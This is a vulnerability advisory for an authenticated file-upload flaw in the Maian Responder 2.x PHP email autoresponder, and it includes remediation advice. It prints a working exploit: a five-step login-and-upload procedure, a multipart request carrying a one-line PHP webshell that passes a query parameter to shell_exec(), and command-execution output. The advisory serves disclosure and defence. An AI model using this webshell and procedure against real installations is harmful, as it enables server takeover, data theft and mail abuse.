# Maian Responder 2.x - Authenticated Unrestricted File Upload via addAttachments() Leading to PHP Code Execution

## 1. Overview

Maian Responder 2.x is a self-hosted email autoresponder and email-marketing application published by Maian
Script World. It is written in PHP and built on the shared Maian Media framework - the same class library,
the same `class.system.php` bootstrap, the same `mswEncrypt()` helper, the same `SECRET_KEY` /
`LG_USER` / `LG_PASS` configuration model, the same `resp_access` session flag and the same per-request
CSRF token scheme that the vendor's other products in this lineage use. That shared lineage matters for
reading this document, because it tells the analyst where to look first: an upload handler in this
codebase is not a black box derived from a stripped binary, it is a readable PHP function whose entire
decision surface can be enumerated by opening the file.

The distribution model is what makes the analysis cheap and the finding unambiguous. The application ships
as plain PHP source. There is no ionCube or Zend guard layer in the tree examined, no packed binary, no
opaque bytecode container. Every step from the HTTP request to the filesystem call documented below was
established by reading the shipped source, not by decompiling anything; the phrase "source identification"
in this document therefore means what it says, and the reading can be reproduced by anyone holding the
same distribution.

The deployment shape is a conventional LAMP arrangement. In the environment used for this research the
application ran under PHP 8.3 with the Apache 2.4 module, backed by MySQL 8, as two Docker Compose
services: `maian-responder-web` built from `php:8.3-apache`, and `maian-responder-db` from `mysql:8`, on a
private Compose network, with the application tree mounted from the research working directory into
`/var/www/html`. The web service published the application on the loopback interface only, at
`127.0.0.1:8190`, and the database on `127.0.0.1:3320`. Both bindings are laboratory containment decisions.
Nothing in the application restricts its admin panel to the local host, and the publisher's documented
install shape places the same tree under a normal virtual host; the loopback publication is a property of
the harness, is called out again in Section 9 and in the CVSS discussion, and should not be read as a claim
that the product is local-only.

The whole application is administered through one front controller, `/admin/index.php`. The parameter `p`
selects a page, and `ajax-ops` selects an AJAX operation. Session state is carried in a PHP session cookie,
and the application marks an authenticated administrator by setting the session flag `resp_access`. The
feature set behind that flag is the ordinary one for this product class: campaigns, message templates,
contact lists, delivery configuration, and attachments for campaigns. The attachment feature is the subject
of this advisory.

Section 2 states the defect. Sections 3 through 7 establish the chain from the authentication boundary
through the attack surface to the source, the sink and the data flow between them. Section 8 reconstructs
the exploit, Section 9 reproduces the recorded dynamic evidence and states exactly what that evidence
covers and what it does not, Section 10 argues reachability and impact, Section 11 gives the remediation,
and Section 12 records the CWE mapping.

## 2. Vulnerability Summary

The defect in one sentence: the authenticated campaign attachment handler writes the uploaded part to a
PHP-executable directory inside the document root, under a filename whose extension it never validates, so
an administrator session can place an executable script at a stable, unauthenticated URL and run commands
with the web server's identity.

The research record classifies the defect as CWE-434, unrestricted upload of a file with a dangerous type,
and records the command execution that follows as CWE-78, operating-system command injection, because the
uploaded file is a PHP script whose body passes a request parameter to `shell_exec()`. The distinction
matters for how the advisory should be read: there is no command-injection sink anywhere in the
application's own code that an attacker reaches directly. The injection lives entirely inside the script
the attacker was allowed to install. The application's contribution to the chain is the missing
extension control and the missing execution guard on the destination directory.

Three properties make this a finding rather than an intended capability:

- The handler is reachable by an administrator, but its output is not administratively scoped. The uploaded
  file is served to unauthenticated visitors, so the privilege required to create the artifact and the
  privilege required to use it are different, and the second one is nothing.
- The destination directory is inside the document root and is served by the same PHP-capable Apache
  instance that serves the application. Nothing between the directory and the interpreter filters `.php`.
- The filename cleaning routine that the handler does apply is a stem cleaner. It removes characters from
  the part of the name before the last dot and then re-attaches the original extension, which means the one
  component that determines executability is the one component that is preserved byte for byte.

The finding is independent of the vendor's other upload handlers. The function analysed here is
`campaigns::addAttachments()` in `control/classes/class.campaigns.php`, a campaign-specific handler with its
own validation path; it is not the banner-upload handler of the vendor's cart product, and it is not the
product-picture handler of the vendor's other commerce line. Those are separate functions in separate
classes with separate call sites. A patch written for one of them does not touch this one, which is why the
record treats this as its own finding rather than as a variant report.

Prerequisites, stated narrowly: a valid administrator credential, network reachability to the admin panel,
and the ability to complete the CSRF handshake that any legitimate administrator completes. No second
vulnerability is required, no race is required, and no configuration weakness beyond the product's own
default is required.

## 3. Authentication Boundary

The boundary is real, and the advisory's severity depends on stating it correctly. Three mechanisms stack
on the admin panel:

- A PHP session. The application sets a session cookie and records successful authentication in the session
  under the flag `resp_access`. Requests without that flag are not treated as administrative requests.
- A per-request anti-CSRF token. Every admin page renders the token into a meta tag,
  `<meta name="x-header-csrf" content="...">`, and state-changing requests are expected to return it in the
  `X-CSRF-TOKEN` request header. The research script extracts the token from the login page, then fetches a
  fresh one from the page that performs the upload, because the token is bound to the page that issued it.
- A credential comparison keyed to the installation. The login handler compares
  `mswEncrypt($pass . SECRET_KEY)` against `mswEncrypt(LG_PASS . SECRET_KEY)`, where `mswEncrypt()` is a
  SHA-1 construction and `SECRET_KEY` is a per-installation random value. Two installations with the same
  administrator password therefore do not share a stored comparison value, and the stored value cannot be
  replayed against a different installation.

The record establishes, from this pass, that the boundary holds: there is no default-credential fallback in
the login path, and there is no route that reaches the admin controllers with the check disabled (no
`security=none` style bypass). The authentication class for this advisory is therefore Authenticated - an
administrator session in the application's admin panel - and the chain consumes that session as a
legitimate administrator would.

One pre-authentication obstacle is worth recording because it explains why the reproduction environment
looks the way it does. Before the login page renders, an environment check function `_sys_check` at
`mm.php:254` verifies three conditions: that the install directory is in the expected state, that the IMAP
extension is available, and that `session.save_path` is usable. Each failing condition terminates the
request with `die()`, which means a container that lacks any of the three never reaches the login form at
all. In the research harness each condition was satisfied in turn, after which authentication proceeded
normally. This is an environment prerequisite, not a security control; it neither mitigates the upload
defect nor contributes to it.

What the boundary does not do is constrain the artifact. Once the upload succeeds, the file is served by
Apache to any client that requests its URL, with no session, no token and no referer. That asymmetry - an
administrator-only write that produces an unauthenticated read and execute - is the reason the finding
scores as high as it does on confidentiality, integrity and availability despite requiring the highest
privilege tier the product offers.

## 4. Attack Surface

The attack surface of this finding is one route, one operation and two functions.

The route is `/admin/index.php?p=new-file`. The `p` parameter selects the "new attachment" page of the
campaign editor. The page renders a form whose submission posts back to the same route with `add=1`, an
array field `name[]` carrying the display names of the parts, and an array field `file[]` carrying the
multipart file parts themselves. The page also renders the CSRF token that the subsequent POST must carry.

The operation behind that page is the AJAX handler `new-attachment`, which dispatches into
`campaigns::addAttachments()`. The dispatch is direct: the record finds no additional filter, capability
check or content-type gate between the route and the function once the session and token checks have
passed. A second function in the same class, `updateAttachment()`, contains the same write construction and
is reachable from the attachment-editing path; the record identifies it statically and does not exercise it
dynamically. Both belong to the same remediation unit.

The reason this surface is exploitable is a property of the destination rather than of the route.
`ATTACH_FOLDER` is defined at `control/options.php:41`:

```php
define('ATTACH_FOLDER', substr(__dir__, 0, -8) . DIRECTORY_SEPARATOR . 'content' . DIRECTORY_SEPARATOR . 'attachments');
```

The expression resolves relative to the `control` directory and produces `content/attachments`, a sibling of
`control` under the application root - inside the document root, served by the same virtual host, executed
by the same PHP module. The record also notes the inconsistency: the application does apply a
`Deny from all` directive to some upload locations in the same tree, including the `admin/import` path,
but the campaign attachment directory carries no such directive and no `php_flag engine off` equivalent.
The product therefore contains the right defence and applies it unevenly; the campaign attachment handler
writes to the wrong side of that unevenness.

## 5. Sink Identification

Two sinks share one shape, both taken from the record's source enumeration:

```
control/classes/class.campaigns.php:
  L160  move_uploaded_file($tmp, ATTACH_FOLDER.'/'.$file)   # addAttachments()
  L231  move_uploaded_file($tmp, ATTACH_FOLDER.'/'.$file)   # updateAttachment()
```

The record's audit of both call sites checks for three defences and finds none of them: no extension
allowlist on `$file`, no `finfo` inspection of the temporary file's actual content, and no `.htaccess` (or
equivalent server configuration) preventing the destination directory from executing PHP. That is the
entire finding at sink level. `move_uploaded_file()` is not a hardening primitive - it moves the uploaded
temporary file to a caller-chosen path and preserves the caller-chosen name - so with no extension check in
front of it and no execution guard behind it, the function reliably writes a working PHP script wherever
the attacker's filename points.

The path itself is not attacker-controlled beyond the filename component: `ATTACH_FOLDER` is a compile-time
constant and the concatenation appends a single path segment. That is why the exploit does not need path
traversal and why the filename cleaning routine's treatment of directory separators is not the issue here.
The issue is narrower and, in a sense, more embarrassing: the code goes to the trouble of sanitising the
name and then deliberately restores the part it should have been checking.

Reachability of the sink from the network is a second, independent question, and it is answered by the same
constant. Because `content/attachments` sits under the document root and the tree is served by Apache with
the PHP module loaded, a file written there is not merely stored - it is routed to the interpreter when
requested with a `.php` extension. The record confirms this in the dynamic phase rather than inferring it
(Section 9).

## 6. Source Identification

The source is the multipart field `file[]`, with its display-name companion `name[]` and the `add=1`
marker. The handler reads the uploaded part's client-supplied filename from
`$_FILES['file']['name'][$i]` and uses it, after cleaning, as the destination filename. The client-supplied
name is fully attacker-controlled: it is the `filename=` parameter of the `Content-Disposition` header on
each multipart part, and no layer between the browser and the handler rewrites it in the default
configuration.

The complete pre-sink path recorded for `addAttachments()` is:

```
$_FILES['file']['name'][$i]                          # attacker-controlled filename
  -> campaigns::invalidChars($_FILES['file']['name'][$i])   # class.campaigns.php:254
  -> $file                                              # cleaned filename (extension preserved)
  -> move_uploaded_file($tmp, ATTACH_FOLDER.'/'.$file)  # L160 writes into content/attachments/
  -> GET /content/attachments/<file>?cmd=...            # web reachable, PHP executes
```

Two observations about this source. First, the only validation between the request and the sink is
`invalidChars()`, so that function is the whole of the product's input handling for this parameter; there
is no second stage to catch what it lets through. Second, the multipart structure means the attacker does
not need to smuggle anything past a content-type expectation: the part is sent as
`application/octet-stream`, which is what an ordinary attachment upload looks like, and the handler does not
inspect the declared type either.

## 7. Data Flow

The interesting step is `invalidChars()`, recorded at `control/classes/class.campaigns.php:254`:

```php
function invalidChars($name) {
  $ext = substr(strrchr(strtolower($name), '.'), 1);
  return (ATTACH_CLEAN ? preg_replace('/[\s\W]+/', '', substr($name, 0, -(strlen($ext) + 1))) . '.' . $ext : $name);
}
```

Read it in three parts. The first line locates the extension: it lowercases the name, takes everything from
the last dot onward, and strips the dot, leaving `$ext`. The second line, when the `ATTACH_CLEAN` constant
is enabled, applies `preg_replace('/[\s\W]+/', '', ...)` to `substr($name, 0, -(strlen($ext) + 1))` - that
is, to the stem only, everything before the final dot - and then concatenates a literal dot and the
untouched `$ext`. The third part is the conditional: when `ATTACH_CLEAN` is off, the name passes through
completely unchanged, which is an even weaker path but is not the one the exploit relies on.

The consequence for the exploit is direct. Take the name `shell.php`. The extension is `php`. The stem is
`shell`, which contains no whitespace and no non-word character, so the replacement is a no-op. The return
value is `shell` + `.` + `php` = `shell.php`. The handler then moves the part to
`content/attachments/shell.php`. A name with characters in the stem - `sh ell.php` or `sh;ell.php` - has
those characters stripped from the stem while the extension survives, so the sanitiser never becomes the
obstacle: the attacker's payload name can always be chosen so that the stem is already clean.

The sanitisation is therefore not merely incomplete, it is aimed at the wrong component. It defends against
a filename that will confuse a human reading a directory listing; it does not defend against a filename
that will be interpreted by a web server. The record contrasts this with the vendor's greetings product,
whose equivalent routine is a full allowlist and which is recorded as not exploitable - which is useful
because it shows the vendor knows how to do this, and that the campaign handler simply does not.

The data flow continues after the write. The stored file has a stable, predictable-by-the-attacker URL:
`/content/attachments/<name>`. Apache, configured with the PHP module, hands any `.php` request under the
document root to the interpreter, which compiles and runs the file. The file's body in the recorded
exploit is a one-line script that echoes the result of `shell_exec()` on the `cmd` query parameter, which
closes the loop between "arbitrary file write" and "arbitrary command execution".

## 8. Exploit Construction

The exploit is short because the application does the work. Its five steps, as recorded:

1. Fetch `/admin/index.php` and extract the anti-CSRF token from the `x-header-csrf` meta tag, keeping the
   session cookie the response sets.
2. Authenticate with `POST /admin/index.php?ajax-ops=login`, sending `u`, `p` and `rm=no` in the body and
   the token in the `X-CSRF-TOKEN` header, with `X-Requested-With: XMLHttpRequest`. Success is the JSON body
   containing `"status":"ok"`, after which the session carries `resp_access`.
3. Fetch `/admin/index.php?p=new-file` to obtain a fresh token for the upload POST.
4. Post the multipart body to the same route: `add=1`, `name[]=shell`, and a `file[]` part whose filename
   is `shell_<uuid>.php` and whose body is the PHP payload.
5. Request `/content/attachments/shell_<uuid>.php?cmd=<command>` and read the command output from the
   response body.

The multipart body that step 4 sends, reconstructed from the recorded request shape:

```
--<boundary>
Content-Disposition: form-data; name="add"

1
--<boundary>
Content-Disposition: form-data; name="name[]"

shell
--<boundary>
Content-Disposition: form-data; name="file[]"; filename="shell_7507174e.php"
Content-Type: application/octet-stream

<?php echo shell_exec($_GET["cmd"]); ?>
--<boundary>--
```

Three construction choices deserve comment. The payload filename carries a random eight-hex-character
suffix (`shell_7507174e.php` in the first recorded run, `shell_ea54c6bb.php` in the second) because the
handler rejects a duplicate name, so a repeat run of the script against the same instance needs a fresh
name each time; the record notes that this is what makes the script repeatable. The part is declared
`application/octet-stream` rather than `application/x-php`, not because the handler checks, but because
declaring a benign type keeps the request indistinguishable from a normal attachment in any content-type
based monitoring. And the whole request is a completely ordinary administrator action: an authenticated
session, a valid token, and a form field named exactly what the page's own form names it.

The payload itself is the smallest thing that proves execution: it invokes `shell_exec()` on the `cmd`
parameter and echoes the result. There is no obfuscation, no encoding, no evasion, because none is needed.
The application never looks inside the file.

## 9. Dynamic Verification

Verification was performed end to end against the self-hosted instance described in Section 1, twice, with
different commands. The recorded stdout of the first run, quoted from the exploitation record and stopping
at the end of the command-output block, is:

```
[*] Step 1: fetching login page to obtain CSRF token...
[+] CSRF token obtained: a54ec8d90e0f18052548ef7a74a6c365...
[*] Step 2: authenticating as admin user "admin"...
[+] Login successful (status:ok, session resp_access set)
[*] Step 3: fetching new-file upload page for fresh CSRF...
[+] Fresh CSRF token obtained: a54ec8d90e0f18052548ef7a74a6c365...
[*] Step 4: uploading webshell "shell_7507174e.php" via addAttachments()...
[+] Upload response HTTP 200 (16288 bytes)
[*] Step 5: triggering RCE via GET /content/attachments/shell_7507174e.php?cmd=id
[+] RCE HTTP 200 | output:
---
uid=33(www-data) gid=33(www-data) groups=33(www-data)
---
```

The upload response in that run was HTTP 200 with a 16288-byte body, and the trigger request returned HTTP
200 with the output of `id` as its body. That single exchange establishes the two halves of the claim: the
file was accepted and stored (the upload completed without an error status) and the stored file was
executed by the server under the uploaded name (the trigger returned the command's output rather than the
script's source or a 404).

The second run was designed to answer the obvious objection - that the first result might be an echo of
attacker-supplied data rather than execution. It issued a command with no useful stdout, writing a marker
file instead:

```
[*] Step 5: triggering RCE via GET /content/attachments/shell_ea54c6bb.php?cmd=echo RESP_RCE_MARKER_1786676538 > /tmp/resp_marker.txt
[+] RCE HTTP 200 | output:
---
---
```

The empty output is correct behaviour for a redirection, and the record says so. The confirmation came from
outside the HTTP channel, by reading the file from inside the web container:

```
$ docker exec maian-responder-web cat /tmp/resp_marker.txt
RESP_RCE_MARKER_1786676538
```

The marker value recorded in the file matches the value in the command exactly, and the file exists in the
container's filesystem where only a process running inside that container could have created it. That is
the difference between "the server reflected my string" and "the server ran my command": the marker proves a
real write by the web process, and the write was performed by the identity `www-data` measured in the first
run.

The boundary of this evidence must be stated as plainly as the evidence itself. It is a self-hosted
instance assembled from the application's own source distribution, running on a single host, driven over
the loopback interface, in a Docker Compose stack under the researcher's control. No vendor statement was
obtained. No third-party installation, customer deployment or vendor-hosted service was touched. The
deployment reproduces the documented default install shape - the record explicitly notes that
`content/attachments` is web-reachable after a default installation and that this is not a special
configuration invented for the laboratory - but the reproduction is still a reproduction, and the claim
this advisory makes is bounded by it: the handler behaves as described on the 2.x source in a default-style
deployment, measured as such. No identifier has been assigned to this finding.

## 10. Reachability and Security Impact

Four reachability facts, each taken from the record:

- Authenticated reachability is direct. Once the session carries `resp_access`, the route
  `/admin/index.php?p=new-file` dispatches to `campaigns::addAttachments()` with no additional filter. The
  administrator does not need any special role, plugin or configuration switch.
- The uploaded artifact is web-reachable. `content/attachments` is inside the document root, and the Apache
  PHP module executes `.php` files there. The URL is not protected by the session that created it.
- No man-in-the-middle, no local service and no cache is involved. The chain is plain HTTP request and
  response in both directions; it does not depend on hijacking a local service, on a Redis instance, or on
  any deployment quirk.
- The default install shape is the vulnerable shape. The record is explicit that web reachability of the
  attachments directory follows from a default installation rather than from a laboratory-only change.

The impact follows from the identity the code runs as. The record measures `www-data` (`uid=33`,
`gid=33`) - the Apache worker account. That account owns the application tree and reads the application's
configuration, which in this codebase includes the database credentials and the per-installation
`SECRET_KEY` that keys the administrator password comparison. An attacker with that access can read the
managed data directly from MySQL, alter campaigns and their attachments, and use the application's
configured mail path to send mail as the organisation - the product is an email responder, so outbound mail
is its purpose, not an anomaly. Confidentiality, integrity and availability are all High for that reason:
the primitive is arbitrary code execution inside the component that holds the data.

Persistence is the part most often overstated in upload findings, so state it precisely. The uploaded
script remains on disk and remains reachable at a stable URL until an operator deletes it, so the access
outlives the session that created it - that is straightforwardly true of a file in a document root.
Whether it survives a rebuild of the Compose stack depends on whether the application tree is on a volume,
which is a property of the deployment and was not tested. No escalation to root, no container escape and no
host-level persistence is claimed, and none is needed for the impact above.

Finally, the chain is quiet. From the product's perspective it is one authenticated POST inside a
legitimate administrative action and one ordinary GET for a static file. There is no error, no anomaly in
the response codes, and no traffic pattern that separates it from a campaign being edited by its owner.

## 11. Fix Recommendations

The remediation has a correct order: close the execution path first, because it is cheap and complete, then
fix the validation, because it is the root cause, then cover the sibling handler, because a partial patch
is misleading.

1. Disable execution in `content/attachments`. An `.htaccess` with `Deny from all`, or a rule that turns
   the PHP engine off in that directory, matches the protection the product already applies to other upload
   paths and removes the ability to execute anything uploaded there regardless of its name. This is the
   highest-value single change and it should ship even if the rest is deferred.
2. Add an extension allowlist in the handler. Compare the final, normalised extension of `$file` against
   the set the feature actually needs - images and PDF for campaign attachments - and reject the rest,
   including `.php`, `.phtml`, `.phar`, `.php5` and the executable variants. The check belongs before
   `move_uploaded_file()`, in the handler, not in the form.
3. Validate content, not just the name. Run `finfo` over the uploaded temporary file and reject parts whose
   detected type is not in the allowed set. This is what makes the allowlist meaningful, because a
   name-only check is defeated by whatever rename the attacker was already free to choose.
4. Move storage out of the document root. Store attachments outside the web root and serve them through a
   download script that authenticates the requester and sends `Content-Disposition`, so stored bytes are
   never handed to an interpreter.
5. Repair `invalidChars()`. Cleaning the stem and re-appending an attacker-supplied extension is the
   concrete coding error; either extend the cleaning to the whole name or replace the routine with
   server-generated random names plus a whitelisted extension selected from the validated type.
6. Patch both call sites. `updateAttachment()` at `control/classes/class.campaigns.php:231` carries the same
   construction and was identified statically rather than exercised, so a fix confined to
   `addAttachments()` leaves a path that the same researcher, or the next one, will find.
7. Add a regression test. Upload a part named with a `.php` extension as an administrator and assert either
   a rejection or a stored name that cannot execute; run it against every handler in the product that
   reaches a filesystem write, so the next shared helper cannot reintroduce the pattern silently.
8. Until a patch exists, operators should restrict the admin panel to trusted networks, avoid credential
   reuse, and inspect `content/attachments` for unexpected `.php` files. Because the vulnerable action is
   ordinary administration, "suspicious upload" detection will not fire; a filename-and-extension rule on
   that directory will.

## 12. CWE

CWE-434, unrestricted upload of a file with a dangerous type, is the primary mapping and the one that
describes the application's own defect: the handler accepts a file whose type it never constrains, and
stores it where that type becomes executable.

The record also labels the command execution that follows as CWE-78, operating-system command injection,
because the uploaded script passes a request parameter to `shell_exec()`. That mapping is accurate for what
the script does, and it is useful for describing the outcome, but CWE-434 is the correct root-cause
mapping: the injection is inside the artifact the attacker installed, and had the upload been constrained,
the injection would never have had a runtime. Reporting the finding as CWE-78 alone would misdirect the
fix toward the script's contents, which the attacker controls and which do not exist in the product's code.

No CVE identifier has been assigned to this finding: no identifier assigned. The record names none, and
this advisory does not invent one.

---

Written by the 0day Rubbish Research Team.
